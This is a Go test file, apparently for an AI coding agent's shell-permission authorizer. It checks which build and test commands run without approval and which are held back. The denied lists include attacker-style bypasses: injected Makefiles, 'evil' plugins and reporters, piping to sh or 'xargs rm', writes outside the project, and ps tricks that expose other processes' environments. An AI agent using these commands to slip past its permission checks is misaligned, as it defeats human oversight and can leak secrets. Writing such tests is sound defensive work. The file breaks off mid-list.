package agent_test

import (
	"errors"
	"os"
	"path/filepath"
	"slices"
	"strings"
	"testing"

	"github.com/OplaTech-Studio/kode/internal/agent"
	"github.com/OplaTech-Studio/kode/internal/config"
)

// builder is an authorizer for a project with a few files, with the sandbox turned off or on.
func builder(t *testing.T, mode agent.Mode, off bool, perms config.PermissionsConfig) *agent.Authorizer {
	t.Helper()
	auth, _ := builderIn(t, mode, off, perms)
	return auth
}

func builderIn(t *testing.T, mode agent.Mode, off bool, perms config.PermissionsConfig) (auth *agent.Authorizer, root string) {
	t.Helper()
	base, err := filepath.EvalSymlinks(t.TempDir())
	if err != nil {
		t.Fatal(err)
	}
	root = filepath.Join(base, "repo")
	outside := filepath.Join(base, "outside")
	for _, dir := range []string{filepath.Join(root, ".git"), filepath.Join(root, "web", "src"), outside, filepath.Join(base, "tmp")} {
		if err := os.MkdirAll(dir, 0o700); err != nil {
			t.Fatal(err)
		}
	}
	for link, to := range map[string]string{"repo/away": outside, "repo/my link": outside, "repo/web/l": outside, "tmp/out": outside} {
		if err := os.Symlink(to, filepath.Join(base, link)); err != nil {
			t.Fatal(err)
		}
	}
	for file, text := range map[string]string{filepath.Join(root, ".git", "HEAD"): "ref: refs/heads/main\n", filepath.Join(outside, "x"): "not ours\n"} {
		if err := os.WriteFile(file, []byte(text), 0o600); err != nil {
			t.Fatal(err)
		}
	}
	perms.DefaultMode = string(mode)
	auth, err = agent.NewAuthorizer(agent.AuthorizerOptions{
		Shell: "zsh", Config: perms, WorktreeRoot: root, HomeKodeDir: filepath.Join(base, "home"), SandboxTmpDir: filepath.Join(base, "tmp"),
		SandboxAvailable: true, SandboxOff: off,
	})
	if err != nil {
		t.Fatal(err)
	}
	return auth, root
}

var builds = []string{
	"go test ./...", "go build ./...", "go vet ./cmd/... ./internal/x", "go fmt ./...", "gofmt -l .", "gofmt -w web", "go test -race -count=1 -run 'TestA|TestB$' ./internal/agent",
	"go test ./... -run TestX -v", "go test -timeout 5m -tags=integration ./x -args -update", "go -C web test ./...", "go build -o bin/kode ./cmd/kode", "go build -o $TMPDIR/kode ./cmd/kode",
	"go test -coverprofile=$TMPDIR/c.out ./...", `go test "-coverprofile=cover.out" ./...`, "golangci-lint run", "golangci-lint run --fix --timeout 5m ./web/...", "golangci-lint run -c .golangci.yml",
	"npm test", "npm run test", "npm run lint", "npm run build", "npm run typecheck --silent", "npm test -- --run src/a.test.ts", "npm --prefix web test", "npm run test -w @shop/web", "npm run lint -- --fix",
	"yarn test --coverage", "yarn run build", "pnpm -r test", "pnpm --filter web run build", "bun test", "bun run lint", "pnpm test cart", "npm test -- --watchAll=false -t 'adds a line'",
	"tsc --noEmit", "tsc -p web/tsconfig.json --noEmit", "eslint . --ext .ts,.tsx --max-warnings=0", "eslint --fix src", "vitest run", "vitest run src/a.test.ts --coverage", "jest --ci --runInBand",
	"pytest", "pytest -q tests/test_a.py::TestA::test_b", "pytest -x -k 'a and not b' --tb=short", "python -m pytest -q", "python3 -m pytest tests -n auto", "pytest -p no:cacheprovider -q",
	"ruff check .", "ruff check --fix src", "ruff format --check .", "mypy src --strict", "cargo test", "cargo build --release", "cargo check --all-targets", "cargo clippy --all-targets -- -D warnings",
	"cargo fmt --all -- --check", "cargo test parse -- --nocapture", "make test", "make -j4 build lint", "make -C web test", "make check",
	// what stands around them
	"cd web && go test ./...", "go test ./... 2>&1", "go test ./... 2>&1 | tail -50", "go test ./... | grep FAIL", "go vet ./... && go test ./...", "npm run lint && npm test", "go build ./... ; go test ./...",
	"go test ./... > $TMPDIR/out.txt 2>&1", `go test ./... > "$TMPDIR/out.txt" 2>&1; tail -50 "$TMPDIR/out.txt"`, "go test ./... &> $TMPDIR/out.txt", "CGO_ENABLED=0 go test ./...", "CI=1 npm test 2>&1 | tail -20",
	"GOOS=linux GOARCH=arm64 go build -o $TMPDIR/k ./cmd/kode", "time go test ./...", "timeout 300 npm test", "rm -rf web/dist && npm run build", "cd $TMPDIR && go test ./...", "NODE_ENV=test npm test || true",
	"go test ./... > /dev/null", "gofmt -l . && git status --short", `go test ./...; echo "exit: $?"`, "go test ./... | tail -5; echo ${PIPESTATUS[0]}", "set -o pipefail; npm test 2>&1 | tail -20",
	"set -euo pipefail && go build ./...", "npm test 2>&1 | tee $TMPDIR/out.txt", "npm test | tee -a $TMPDIR/out.txt | tail", "mv web/a web/b && go build ./...", "go build -o /dev/null ./cmd/x",
	`go build -ldflags "-s -w" ./...`, "go build -ldflags='-s -w -X main.version=1.2' -o bin/x ./cmd/x", "make -j 4 test", "make -j8 check", "python -m mypy src", "python3 -m ruff check .", "pytest -rA -q",
	"pytest --log-cli-level=INFO --asyncio-mode=auto --reruns 2", "gofmt -l web/*.go", "pytest web/s*", "GOWORK=off go build ./...", "GOTOOLCHAIN=local go vet ./...", "env CI=1 npm test", "env CI=1 NO_COLOR=1 npm test",
	"export CI=1 && npm test", "export CI=1 GOWORK=off; go test ./...", "go -C web test -coverprofile=c.out ./...", "npm --prefix web run lint", "make -C web -j2 test", "vitest run --reporter=verbose",
	"npm test -w web -- --coverage", "go test ./... > $TMPDIR/a.txt; go vet ./... > $TMPDIR/b.txt", "cd web && npm test > $TMPDIR/a.txt; npm run lint", `go test ./...; echo "exit $?."`, "npm t", "cargo clippy -- -Dwarnings", "pytest -W error::DeprecationWarning", "pytest -W ignore -q", "go -C web vet -v ./...", "go vet main.go", "make --jobs=4 test", "cd web && pytest --cov-report=xml:src/x",
	`echo "exit $?: done"; npm test`, "jest --config web/jest.config.js", "ruff check --config web/ruff.toml .", "golangci-lint run -E govet,errcheck",
}

// The second model decides about each of these, and with it a person where there is none.
var notBuilds = []string{
	"go generate ./...", "go run ./cmd/kode", "go install ./...", "go get x", "go mod tidy", "go tool x", "npx tsc", "bunx vitest", "npm install", "npm ci", "npm run deploy", "npm publish", "npm run release",
	"npm run test:e2e", "yarn lint", "pnpm build", "yarn", "npm exec vitest", "pip install x", "cargo run", "cargo install x", "cargo publish", "cargo +nightly test", "make", "make install", "make test deploy",
	"make deploy", "./test.sh", "./node_modules/.bin/eslint .", "python test.py", "python -c 'import pytest'", "python -m http.server", "python -m pytest_x", "ruff clean", "vitest", "vitest init browser", "tsx a.ts",
	// options that start another program, or read or write elsewhere
	"go test -exec ./x ./...", "go test --exec=./x ./...", "go build -toolexec ./x ./...", "go vet -vettool=./x ./...", "go build -o /tmp/x ./...", "go build -o ../x ./...", "go test -o=/tmp/x ./x",
	"go build -overlay o.json ./...", "go build -ldflags '-extld=./x' ./...", "go test -coverprofile=/tmp/c ./...", "go test -coverprofile ../c ./...", "go test ../other/...", "go test /srv/other/...", "go -C /srv test ./...",
	"go -C .. test ./...", "go test ./away/...", "go build -modfile=../go.mod ./...", "go test -outputdir=$HOME ./...", "go test ./... -args -out=/etc/x", "gofmt -w /srv/x", "gofmt -cpuprofile=x .",
	"golangci-lint run -c /srv/x.yml", "golangci-lint run --config=../x.yml", "golangci-lint run --out-format=json:/srv/x", "golangci-lint custom", "golangci-lint cache clean",
	"npm --prefix ../x test", "npm --prefix=/srv/x test", "npm test --script-shell=./x", "npm run build -- --publish always", "npm run build -- publish", "npm test -- --config=/srv/x", "npm test -- --globalSetup ./x",
	"yarn --cwd /srv/x test", "bun --preload ./x test", "bun test --preload ./x", "pnpm -C ../x test", "pnpm -C.. test", "tsc -p /srv/x", "tsc --outDir /srv/x", "tsc @args.txt", "eslint -c /srv/x .",
	"eslint --rulesdir x .", "eslint --plugin x .", "eslint . --output-file=/srv/x", "eslint --config='my link/x' .", "vitest run --config /srv/x", "jest --config '{\"globalSetup\":\"/srv/x\"}'",
	"jest --config /srv/x", "pytest /srv/x", "pytest -c /srv/x", "pytest -c/srv/x", "pytest --rootdir=../x", "pytest -p evil", "pytest -pevil", "pytest -o addopts=-pevil", "pytest --basetemp=.", "pytest @args.txt",
	"pytest --junitxml=/srv/x.xml", "pytest --cov-report=xml:/srv/x", "ruff check --config /srv/x .", "ruff check --config \"extend='/srv/x'\" .", "mypy --python-executable ./x src", "mypy --install-types src",
	"cargo test --manifest-path=/srv/Cargo.toml", "cargo build --config build.rustc-wrapper=./x", "cargo build --target-dir /srv/x", "cargo clippy -- -C linker=./x", "cargo build -- x", "cargo -Zunstable test",
	"make -f /srv/Makefile test", "make -C .. test", "make -C.. test", "make test SHELL=./x", "make test CC=./x", "make --eval='$(shell x)' test", "go test ./... --", "npm test ~/x", "pytest --rootdir=~/x",
	// settings that name a program, a path or an address, and what else stands around
	"PATH=./bin go test ./...", "GOFLAGS=-toolexec=./x go test ./...", "NODE_OPTIONS=--require=./x npm test", "CC=./x go build ./...", "PYTEST_ADDOPTS=-pevil pytest", "RUSTC_WRAPPER=./x cargo build",
	"GOPROXY=http://x go build ./...", "CI=$(x) npm test", "CI=/srv npm test", "TMPDIR=/srv go test ./... > $TMPDIR/x", "CI=1 cat web/a", "npm_config_script_shell=./x npm test", "CI=1",
	"cd .. && go test ./...", "cd /srv && npm test", "cd ~ && make test", "cd away && go test ./...", "go test ./... > /srv/x", "go test ./... > ../x", "go test ./... > .git/config", "go test ./... > $TMPDIR/../x",
	"go test ./... > $TMPDIR/a > /srv/x", "go test ./... < /srv/x", "go test ./... &", "! go test ./...", "go test $(x)", "go test $PKG", "go test ./... | sh", "go test ./... | tee /srv/x", "go test ./... | xargs rm",
	// what an attacker has found
	"echo 'test:;touch OWNED' | make -f - test", "echo x | make -f- test", "echo x | make --file=- test", "go test -mod=mod example.com/evil", "go test example.com/evil", "go build example.com/evil/cmd", "go vet x/y",
	"go build -modfile=web/go.mod ./...", "GO111MODULE=off go test ./x", "npm --lo exec run test", "npm --lo install run test", "npm --log publish run test", "npm --loglevel exec run test", "yarn --cw add test",
	"bun --filter add test", "bun --cwd x test", "npm test > $TMPDIR/out/x", "npm test | tee $TMPDIR/out/x", "make -Caway test", "make -kCaway test", "cd web && make -Cl test", "make -fawayfile test",
	"pnpm -Caway test", "pytest -cawayfile", "eslint -oawayfile .", "ruff check -oawayfile .", "go -C web build -o l/bin .", "go -C web test -coverprofile=l/cover .", "go -C web test ./l", "make -C web -C l test",
	"make -C web -f l/Makefile test", "npm --prefix web test -- l/x", "yarn --cwd web test l/x", "vitest run --root web l/x", "mypy -m @args.txt", "pytest -k @args.txt", "ruff check --select @args.txt .",
	"cargo clippy -- -D @args.txt", "jest --reporters=./evil.js", "jest --coverageReporters=./evil.js", "vitest run --reporter ./evil.ts", "vitest run --environment ./evil.ts", "vitest run --pool ./evil.ts",
	"eslint -f ./evil.js .", "npm test -- --reporter ./evil.js", "jest --reporters evil", `ruff check --config 'cache-dir="\u002fsrv\u002fcache"' .`, "jest -t --globalSetup=./x", "pytest -k -pevil", "pytest --tb",
	"set -x; npm test", "set -- a; npm test", "set -o vi; npm test", "npm test | tee web/x", "npm test | tee $TMPDIR/a web/x", "echo $HOME; npm test", "echo ${?:-$(x)}; npm test", "export PATH=./x; npm test", "export CI; npm test",
	"declare CI=1; npm test", "env -i npm test", "env PATH=./x npm test", "GOWORK=./go.work go test ./...", "GOTOOLCHAIN=go1.99 go test ./...", "go build -ldflags '-s -linkmode=external' ./...",
	"go build -ldflags '-X main.a=b -extld=x' ./...", "pytest */x.py", "pytest *.py", "gofmt -w ../*.go", "gofmt -w a*/x", "pytest -pno:x -pevil", "make -j ./x test", "python -m pip install x", "pytest -W error::evil.Cls -p x",
	`pytest ""`, `npm test ""`, "go test -o= ./x", "mypy --config-file= src", `make -C "" test`, `eslint ''`,
	`echo 'test:;touch OWNED' | tee $TMPDIR/Makefile && make -C $TMPDIR test`, "cat web/a | tee $TMPDIR/x", "npm test; echo x | tee $TMPDIR/x", "tee $TMPDIR/x", "npm test | cat | tee $TMPDIR/x web/x",
	"go -C web test -skip -ldflags=-s ./l", "go test -skip -ldflags=-s example.com/evil", "go test -run '-ldflags=-s' ./x example.com/evil", "make -f -j 4 lint test", "pytest -c -rA web/x",
	`echo "$?[PATH=5]" && npm test`, `echo "$?[TMPDIR=5]" && npm test`, "echo $?[1]; npm test", "make -C we? test", "make -C we? -f l/Makefile test", "go -C we? test ./l", "go -C web vet ./sr?",
	"go -C web test -outputdir=src -coverprofile=deep/cover .", "bun --cwd=web test l/x", "bun --cwd run test", "make -f4 test", "go test example.com/evil.go", "go vet example.com/evil/x.go",
	`jest --config '{"globalSetup":"./evil.js"}'`, `ruff check --config 'extend="web/x"' .`, "pytest -W error::evil.Cls", "pytest -W error::web.x",
	"gofmt 'test:;touch OWNED #' 2>&1 | tee $TMPDIR/Makefile; make -C $TMPDIR test", "gofmt 'test:;touch OWNED #' > $TMPDIR/Makefile 2>&1; make -C $TMPDIR test",
	"gofmt 'test:;touch OWNED #' > $TMPDIR/Makefile 2>&1; cd $TMPDIR && make test", "gofmt 'x' > $TMPDIR/m 2>&1; make -f $TMPDIR/m test", `echo "$?:F:PATH=5:h" && npm test`, "echo $?:F:PATH=5:h; npm test",
	`echo $?:"F:PATH=5:h"; npm test`, "npm -w w* run test", "pnpm -F w* run test", "go -C web test -run ./s* ./x", "go test -run w* ./x", "pytest -k w* tests", "go test ./x -args -test.cpuprofile=l/prof",
	"go test ./x -args -out=l/prof", "npm -w web test -- l/x", "pnpm --filter ./web test l/x", "bun --filter=./web test l/x", "pnpm -r test l/x",
	"mv web x && pytest x", "go() { x; }; go test ./...", "eval go test ./...", "sudo make test", "sh -c 'go test ./...'", "echo x > $TMPDIR/x", "cat web/a > $TMPDIR/x", "if go test ./...; then x; fi",
}

// With the sandbox turned off auto mode runs builds and tests of the project at once, and
// leaves everything else to the second model.
func TestBuildsRunAtOnceWithoutTheSandbox(t *testing.T) {
	t.Parallel()
	auth := builder(t, agent.ModeAuto, true, config.PermissionsConfig{})
	for _, command := range builds {
		if plan := auth.EvaluateShell(command); plan.Decision != agent.DecisionAllow {
			t.Errorf("%s: %s, %s", command, plan.Decision, plan.Reason)
		} else if plan.NeedsNetwork {
			t.Errorf("%s needs the network", command)
		}
	}
	for _, command := range notBuilds {
		if plan := auth.EvaluateShell(command); plan.Decision == agent.DecisionAllow {
			t.Errorf("%s: runs at once", command)
		}
	}
}

// A module, a crate or a package is a name for a place that the user may have closed. Where kode
// cannot find the place for certain, the second model decides. A build that names nothing runs as
// without the rules.
func TestNamesOfAClosedPlace(t *testing.T) {
	t.Parallel()
	auth, root := builderIn(t, agent.ModeAuto, true, config.PermissionsConfig{DenyPaths: []string{"secrets/**", "web/keys.py", "web/typed.pyi", "tests/api.rs", "crate/tests/inner.rs", "web/keys.test.ts", "crates/vault/**", "more/tests/**", "deep/secrets/**"}})
	for file, text := range map[string]string{
		"go.mod": "module example.com/app // the app\n\ngo 1.27\n", "secrets/x.py": "", "web/keys.py": "", "web/a.py": "", "deep/secrets/x.go": "", "deep/go.mod": "module example.com/deep\n",
		"swapped/go.mod": "module example.com/swapped\nreplace example.com/swapped/x => ../secrets\n", "swapped/x/x.go": "", "internal/store/store.go": "",
		"quoted/go.mod": "module example.com/quoted\nreplace example.com/quoted/x => \"../secrets\"\n", "quoted/x/x.go": "", "other/go.mod": "module example.com/other\nreplace example.com/lib => ../lib\n", "other/x/x.go": "",
		"works/go.mod": "module example.com/works\n", "works/x/x.go": "", "sub/go.mod": "module example.com/app/sub\nreplace example.com/app/sub/x => ../secrets\n", "sub/x/x.go": "", "crate/tests/inner.rs": "", "tests/inner.rs": "", "src/main.rs": "", "web/keys.test.ts": "", "crates/vault/src/main.rs": "", "vault/x.rs": "", "crate/tests/shut.rs": "", "more/tests/shut.rs": "", "tests/shut.rs": "",
		"works/go.work": "use (\n\t.\n\t../secrets\n)\n", "tests/api.rs": "", "tests/plain.rs": "", "api/a.py": "", "web/typed.pyi": "", "web/typed.py": "",
	} {
		file = filepath.Join(root, file)
		if err := errors.Join(os.MkdirAll(filepath.Dir(file), 0o700), os.WriteFile(file, []byte(text), 0o600)); err != nil {
			t.Fatal(err)
		}
	}
	for link, to := range map[string]string{"open": "secrets", "web/in": "../secrets", "okeys.py": "web/keys.py"} {
		if err := os.Symlink(to, filepath.Join(root, link)); err != nil {
			t.Fatal(err)
		}
	}
	for _, command := range slices.Concat(builds, []string{
		"cargo test --test plain", "go test -tags integration,secrets ./...", "cargo test --features web,secrets", "go test -coverpkg=all ./...", "go test -coverpkg=... ./...", "go -C other test -coverpkg=example.com/other/x ./...", "bun --filter='*' test", "ruff check . --exclude 'secrets.x'", "cargo test -p4", "mypy -m4",
		"mypy .", "mypy -p web", "mypy -m web.a", "mypy --module=web.a", "python -m mypy -m web.a", "pytest --cov", "pytest --cov -q", "pytest --cov web", "pytest --cov=web -q", "pytest --cov=.", "pytest --cov=web.a",
		"go test -coverpkg=./... ./...", "go test -coverpkg=example.com/app/... ./...", "go test -coverpkg=example.com/app ./...", "go test -coverpkg=example.com/app/internal/store,./web ./...",
		"cd internal && go test -coverpkg=example.com/app/internal/store ./...", "go -C internal test -coverpkg=example.com/app/internal/store ./...", "go test -run Test.Secrets ./...", "cargo test -p web",
		"npm test -w web", "pnpm -F web test", "bun --filter=web test", "vitest run --project web", "jest --selectProjects web", "jest --testPathPattern web.src", "pytest -k 'a.b or c'", "go test -timeout 1.5m ./...",
	}) {
		asks := map[string]bool{
			"npm run test -w @shop/web": true, // only its manifest says where that is
			// these read or move a file by themselves
			`go test ./... > "$TMPDIR/out.txt" 2>&1; tail -50 "$TMPDIR/out.txt"`: true, "mv web/a web/b && go build ./...": true,
		}[command]
		if plan := auth.EvaluateShell(command); (plan.Decision == agent.DecisionAllow) == asks {
			t.Errorf("%s: %s, %s", command, plan.Decision, plan.Reason)
		}
	}
	for _, command := range []string{
		"mypy -m secrets.x", "mypy -msecrets.x", "mypy --module=secrets.x", "mypy --module secrets.x", "python -m mypy -m secrets.x", "mypy -m web.a -m secrets.x", "mypy -p secrets", "mypy -m web.keys", "mypy -p nowhere", "mypy -m src.secrets.x",
		"pytest --cov=secrets.x", "pytest --cov secrets.x", "pytest --cov=secrets", "pytest --cov=web.keys", "pytest --cov=nowhere", "cd web && mypy -m keys", "pytest -k secrets", "pytest -k secrets.x",
		"npm test -w @shop/secrets", "npm test --workspace=@shop/secrets", "npm run test -w shop", "pnpm -F secrets... test", "pnpm --filter ...secrets test", "pnpm --filter '{secrets}' test", "pnpm -F '!web' test", "pnpm -F 'web...' test", "bun --filter=@shop/secrets test",
		"go test -coverpkg=example.com/app/secrets ./...", "go test -coverpkg example.com/app/secrets/... ./...", "go test -coverpkg=./web,example.com/app/secrets ./...", "go test -coverpkg=./secrets ./...", "go test -coverpkg=example.com/app/sec... ./...",
		"go test -coverpkg=example.com/other ./...", "go test -coverpkg=example.com/application ./...", "go test -coverpkg=example.com/app/nowhere ./...",
		"go -C deep test -coverpkg=example.com/deep/secrets ./...", "cd deep && go test -coverpkg=example.com/deep/secrets ./...", "go -C swapped test -coverpkg=example.com/swapped/x ./...", "go test ./sec...", "go vet ./.../secrets",
		"cargo test -p secrets", "cargo test -p shop-secrets", "cargo test --package=shop-secrets", "cargo fmt -p shop-secrets", "vitest run --project secrets", "vitest run --project shop", "jest --selectProjects shop", "jest --testPathPattern secrets.x",
		// what an attacker has found
		"go -C sub test -coverpkg=example.com/app/sub/x .", "cd sub && go test -coverpkg=example.com/app/sub/x .", "cargo test -p web --test inner", "cargo test --workspace --test inner", "cargo build --workspace --bin vault", "cargo build -p vault --bin vault", "cargo test -p vault", "cargo test -p crate --test shut", "jest --testPathPattern 'secrets.*test'", "jest --selectProjects=web shop",
		"npm test -w web -- --testPathPattern=keys.test.ts", "jest --collectCoverageFrom='**/keys.test.ts'", "jest --testPathPattern '.*secrets.*'", "jest --collectCoverageFrom='<rootDir>/secrets/**'", "jest --collectCoverageFrom='./**/secrets/**'",
		"mypy -m open.x", "mypy -m web.in.x", "mypy -m okeys", "mypy -m away.x", "pytest --cov=open.x", "go test -coverpkg=example.com/app/open ./...", "go -C quoted test -coverpkg=example.com/quoted/x ./...", "go -C works test -coverpkg=example.com/works/x ./...",
		"golangci-lint run ./sec...", "golangci-lint run sec...", "golangci-lint run ./.../secrets", "jest --testPathPattern 'secrets|web'", "jest --testPathPattern '^secrets/'", `jest --testPathPattern 'web/keys\.py$'`, `jest --testPathPattern 'secrets\/x'`,
		"npm test -- --testPathPattern '^secrets/'", "pytest -k 'secrets or b'", "jest --collectCoverageFrom='{secrets,web}/**'", "jest --collectCoverageFrom='**/secrets/**'", "jest --rootDir web --testPathPattern keys.py",
		"jest --selectProjects web shop", "cargo test --test api", "cargo test --manifest-path deep/Cargo.toml -p secrets", "mypy -m web.typed", "mypy -p web.typed",
	} {
		if plan := auth.EvaluateShell(command); plan.Decision == agent.DecisionAllow {
			t.Errorf("%s: runs at once", command)
		}
	}
}

// A package is called what its manifest says, whatever its directory is called: that one of the
// same name is open says nothing about a package in a closed place.
func TestAClosedPackageWithTheNameOfAnOpenDirectory(t *testing.T) {
	t.Parallel()
	auth, root := builderIn(t, agent.ModeAuto, true, config.PermissionsConfig{DenyPaths: []string{"secrets/**", "packages/one/package.json"}})
	for file, text := range map[string]string{
		"secrets/Cargo.toml": "[package]\nname = \"web\"\n\n[[bin]]\nname = \"run\"\npath = \"r.rs\"\n", "secrets/js/deep/package.json": `{"version": "1", "name":"api"}`, "packages/one/package.json": `{"name": "internal"}`,
		"secrets/js/node_modules/open/package.json": `{"name": "open"}`, "open/package.json": `{"name": "open"}`, "secrets/vitest.config.ts": "export default { test: { name: 'units' } }", "units/a.ts": "", "src/bin/run.rs": "", "src/bin/other.rs": "", "api/a.js": "",
	} {
		file = filepath.Join(root, file)
		if err := errors.Join(os.MkdirAll(filepath.Dir(file), 0o700), os.WriteFile(file, []byte(text), 0o600)); err != nil {
			t.Fatal(err)
		}
	}
	for command, runs := range map[string]bool{
		"cargo test -p web": false, "npm test -w api": false, "pnpm -F internal test": false, "cargo build --bin run": false, "vitest run --project units": false,
		"npm test -w open": true, "cargo build --bin other": true, "cargo test": true, "npm test": true,
	} {
		if plan := auth.EvaluateShell(command); (plan.Decision == agent.DecisionAllow) != runs {
			t.Errorf("%s: %s, %s", command, plan.Decision, plan.Reason)
		}
	}
}

// No crate, module or package is called like a file of keys, so with rules for such files alone
// every build runs at once, and so it does with rules that close no file at all.
func TestRulesThatNoNameCanMean(t *testing.T) {
	t.Parallel()
	for _, perms := range []config.PermissionsConfig{
		{DenyPaths: []string{".env", "**/*.pem"}}, {DenyCommands: []string{"Read(.env)"}}, {DenyPaths: []string{"~/.ssh/**", "~/.aws/credentials", "/etc/**", "~/**/*.pem", ".git/**", "node_modules/**", ".venv/**", "dist/**", ".env"}}, {DenyCommands: []string{"WebFetch(domain:example.com)", "less", "tail -f"}},
	} {
		auth, root := builderIn(t, agent.ModeAuto, true, perms)
		for _, file := range []string{".env", "web/server.pem"} {
			if err := os.WriteFile(filepath.Join(root, file), nil, 0o600); err != nil {
				t.Fatal(err)
			}
		}
		for _, command := range []string{
			"cargo test -p core", "cargo test --test integration", "npm test -w @shop/ui", "pnpm --filter ui... test", "pytest --cov=app", "mypy -m app.main", "vitest run --project unit", "go test -coverpkg=example.com/lib ./...",
		} {
			if plan := auth.EvaluateShell(command); plan.Decision != agent.DecisionAllow {
				t.Errorf("%v: %s: %s, %s", perms, command, plan.Decision, plan.Reason)
			}
		}
	}
}

// Everywhere else they are judged as before.
func TestBuildsAskAsBeforeElsewhere(t *testing.T) {
	t.Parallel()
	for _, mode := range []agent.Mode{agent.ModeDefault, agent.ModeAcceptEdits, agent.ModePlan} {
		auth := builder(t, mode, true, config.PermissionsConfig{})
		for _, command := range []string{"go test ./...", "npm test", "make test", "CI=1 pytest", "go test ./... > $TMPDIR/x"} {
			if plan := auth.EvaluateShell(command); plan.Decision != agent.DecisionAsk {
				t.Errorf("%s: %s: %s", mode, command, plan.Decision)
			}
		}
	}
	rules := config.PermissionsConfig{AskCommands: []string{"go test"}, DenyCommands: []string{"npm test"}, DenyPaths: []string{"secrets/**", "web/secrets/**"}}
	rules.AskCommands = append(rules.AskCommands, "make test", "pytest -x")
	auth := builder(t, agent.ModeAuto, true, rules)
	for command, want := range map[string]agent.Decision{
		"go test ./...": agent.DecisionAsk, "CI=1 go test ./...": agent.DecisionAsk, "cd web && go test ./... | tail": agent.DecisionAsk, "npm test": agent.DecisionDeny, "CI=1 npm test": agent.DecisionDeny,
		"time npm test": agent.DecisionDeny, "pytest secrets/x.py": agent.DecisionAsk, "go vet ./...": agent.DecisionAllow, "pytest": agent.DecisionAllow,
		"go -C web test ./...": agent.DecisionAsk, "make -C web test": agent.DecisionAsk, "make build test": agent.DecisionAsk, "python -m pytest -x": agent.DecisionAsk, "go build ./... && go -C web test .": agent.DecisionAsk,
		"cd web && pytest --cov-report=xml:secrets/x": agent.DecisionAsk, "npm --prefix web test -- secrets/x": agent.DecisionAsk, "make -kCsecrets test": agent.DecisionAsk, "pytest --cov-report=xml:secrets/x": agent.DecisionAsk, "golangci-lint run --out-format=json:secrets/x": agent.DecisionAsk, "jest --config secrets/x.js": agent.DecisionAsk,
	} {
		if plan := auth.EvaluateShell(command); plan.Decision != want {
			t.Errorf("%s: %s (%s), want %s", command, plan.Decision, plan.Reason, want)
		}
	}
	for _, rule := range []string{"tee", "echo", "set", "env"} {
		auth := builder(t, agent.ModeAuto, true, config.PermissionsConfig{AskCommands: []string{rule}})
		for _, command := range []string{"pytest | tee $TMPDIR/x", "pytest; echo x", "set -e; pytest", "env CI=1 pytest"} {
			if plan := auth.EvaluateShell(command); strings.Contains(command, rule) != (plan.Decision != agent.DecisionAllow) {
				t.Errorf("with a question before %s, %s: %s", rule, command, plan.Decision)
			}
		}
	}
	if plan := builder(t, agent.ModeAuto, false, config.PermissionsConfig{}).EvaluateShell("go test -exec ./x ./..."); plan.Decision == agent.DecisionAllow {
		t.Error("with the sandbox on, -exec runs at once")
	}
}

// ps reads some variables as it does its options. It does not matter which statement of the
// command sets one, and with the sandbox turned off the second model hears what is wrong.
func TestAVariableOfPsSetAnywhere(t *testing.T) {
	t.Parallel()
	const says = "sets a variable by which ps"
	held, off := builder(t, agent.ModeAuto, false, config.PermissionsConfig{}), builder(t, agent.ModeAuto, true, config.PermissionsConfig{})
	for _, command := range []string{
		"PS_FORMAT=pid,environ ps -e", "export PS_FORMAT=pid,environ; ps -e", "PS_FORMAT=pid,environ; export PS_FORMAT; ps -e", "declare -x PS_FORMAT=pid,environ; ps -e", `declare -x "PS_FORMAT=pid,environ"; ps -e`,
		"typeset -x PS_PERSONALITY=bsd && timeout 5 ps -e", "export COMMAND_MODE=legacy; ps -e", "for PS_FORMAT in pid,environ; do export PS_FORMAT; ps -e; done", "echo x | while read PS_FORMAT; do export PS_FORMAT; ps -e; done",
		": ${PS_FORMAT:=pid,environ}; export PS_FORMAT; ps -e", "sh -c 'export PS_FORMAT=pid,environ; ps -e'", "export PS_FORMAT=pid,environ; sh -c 'ps -e'", "eval 'export PS_FORMAT=pid,environ'; ps -e",
		"f() { ps -e; }; export PS_FORMAT=pid,environ; f", "(export PS_FORMAT=pid,environ; ps -e) | grep x",
		// each of these has shown the environment of another program with the ps of Linux
		"export I_WANT_A_BROKEN_PS=1; ps -ep 12", "I_WANT_A_BROKEN_PS=1 timeout 5 ps -ep 12", "set -a; for I_WANT_A_BROKEN_PS in 1; do ps -ep 12; done", "sh -c 'export I_WANT_A_BROKEN_PS=1; ps -ep 12'",
		"builtin export PS_PERSONALITY=bsd; ps -ep 12", "'export' PS_PERSONALITY=bsd; ps -ep 12", "export {PS_PERSONALITY,X}=bsd; ps -ep 12", "set -a; read 'PS_PERSONALITY?name '; ps -ep 12", `set -a; printf -v "PS_PERSONALITY" bsd; ps -ep 12`,
		"f() { ps -ep 12; }; eval 'export PS_PERSONALITY=bsd'; f", "for i in 1 2; do ps -ep 12; eval 'export PS_PERSONALITY=bsd'; done", "alias ps='PS_PERSONALITY=bsd ps'; eval 'ps -ep 12'",
		"export LESS=-F PS_PERSONALITY=bsd; ps -ep 12", "export PS_PERSONALITY=bsd LESS=-FRX; ps -ep 12", "typeset +r -x PS_PERSONALITY=bsd; ps -ep 12", "typeset -xF I_WANT_A_BROKEN_PS=1; ps -ep 12",
		"cat <(export PS_PERSONALITY=bsd; ps -ep 12)", "X=$(export PS_PERSONALITY=bsd; ps -ep 12) awk 1", "set -a; echo ${PS_PERSONALITY:=bsd}; ps -ep 12", "set -a; echo $((I_WANT_A_BROKEN_PS=1)); ps -ep 12",
		`set -a; printf "-v" PS_PERSONALITY bsd; ps -ep 12`, "set -a; print -vPS_PERSONALITY bsd; ps -ep 12", "set -a; typeset +x X PS_PERSONALITY=bsd; ps -ep 12", "export -p PS_PERSONALITY=bsd; ps -ep 12", "set -a; print -rv PS_PERSONALITY bsd; ps -ep 12", "cat <<E\n$(export PS_PERSONALITY=bsd; ps -ep 12)\nE",
		"set -a; ((I_WANT_A_BROKEN_PS=1)); ps -ep 12", "export PS_PERSONALITY=bsd; ps -ep 1; curl https://example.com",
	} {
		for name, auth := range map[string]*agent.Authorizer{"with the sandbox": held, "without": off} {
			if plan := auth.EvaluateShell(command); plan.Decision == agent.DecisionAllow || !strings.HasPrefix(plan.Reason, says) {
				t.Errorf("%s, %s: %s, %s", command, name, plan.Decision, plan.Reason)
			}
		}
	}
	// Only the shell knows these names, and the ps beside them has a form for which it matters.
	for _, command := range []string{"export $(cat .env); ps -ef", "x=PS_; export ${x}PERSONALITY=bsd; ps -ep 12", "env PS_$(echo PERSONALITY)=bsd ps -ep 12", "export PS_{PERSONALITY,X}=bsd; ps -ep 12",
